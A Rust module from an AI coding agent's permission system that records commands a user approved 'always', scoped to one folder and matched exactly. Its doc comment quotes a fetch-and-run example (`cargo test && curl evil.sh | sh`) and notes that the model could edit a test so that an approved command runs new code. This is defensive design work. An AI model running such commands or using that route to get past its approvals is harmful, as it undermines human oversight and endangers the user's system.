//! Commands the person answered "always" to, in `work` mode. Kept in
//! `~/.forge-agent/permissions.json`, never in the project: a repository must
//! not be able to give itself permissions.
//!
//! ```json
//! { "bash": { "allow": [{ "command": "cargo test", "folder": "/home/me/project" }] } }
//! ```
//!
//! - **The exact command, not a rule.** A `deny` rule matches when any part of a
//!   command fits, which is right for refusing. For allowing it would let
//!   `cargo test && curl evil.sh | sh` through on `cargo test`. Claude Code has
//!   patterns such as `Bash(npm test *)`; for those every part has to be
//!   checked, and redirections too, which `commands` does not keep.
//! - **In this folder only.** `cargo test` runs whatever the repository says.
//! - The weakest yes there is: `deny`, `ask`, destructive commands and leaving
//!   confinement all come before it (`tools::dispatcher`).
//!
//! NAIVE: a person allows the text `cargo test`, not what it does tomorrow. The
//! model can edit a test, and the allowed command then runs it. `confine` is
//! what limits that.

use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, PoisonError};

use serde::{Deserialize, Serialize};

use super::settings;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AllowedCommand {
    pub command: String,
    /// The workspace, as an absolute path with links followed.
    pub folder: String,
}

/// What is allowed in one session's folder.
#[derive(Debug)]
pub struct Allowed {
    home: PathBuf,
    folder: String,
    commands: Mutex<HashSet<String>>,
}

impl Allowed {
    /// `None` when the folder has no name JSON can hold. Then "always" is not
    /// offered and nothing is allowed.
    pub fn new(home: &Path, workspace: &Path, list: &[AllowedCommand]) -> Option<Self> {
        let folder = workspace.canonicalize().ok()?.to_str()?.to_owned();
        let commands = list
            .iter()
            .filter(|a| a.folder == folder)
            .map(|a| a.command.trim().to_owned())
            .collect();
        Some(Self {
            home: home.to_owned(),
            folder,
            commands: Mutex::new(commands),
        })
    }

    pub fn permits(&self, command: &str) -> bool {
        self.commands
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .contains(command.trim())
    }

    /// Save it, then allow it from now on. Blocks for a moment: it waits for
    /// another session that is saving. When it fails, nothing is allowed.
    pub fn remember(&self, command: &str) -> Result<(), String> {
        let command = command.trim().to_owned();
        settings::add_allowed(
            &self.home,
            AllowedCommand {
                command: command.clone(),
                folder: self.folder.clone(),
            },
        )?;
        self.commands
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .insert(command);
        Ok(())
    }
}
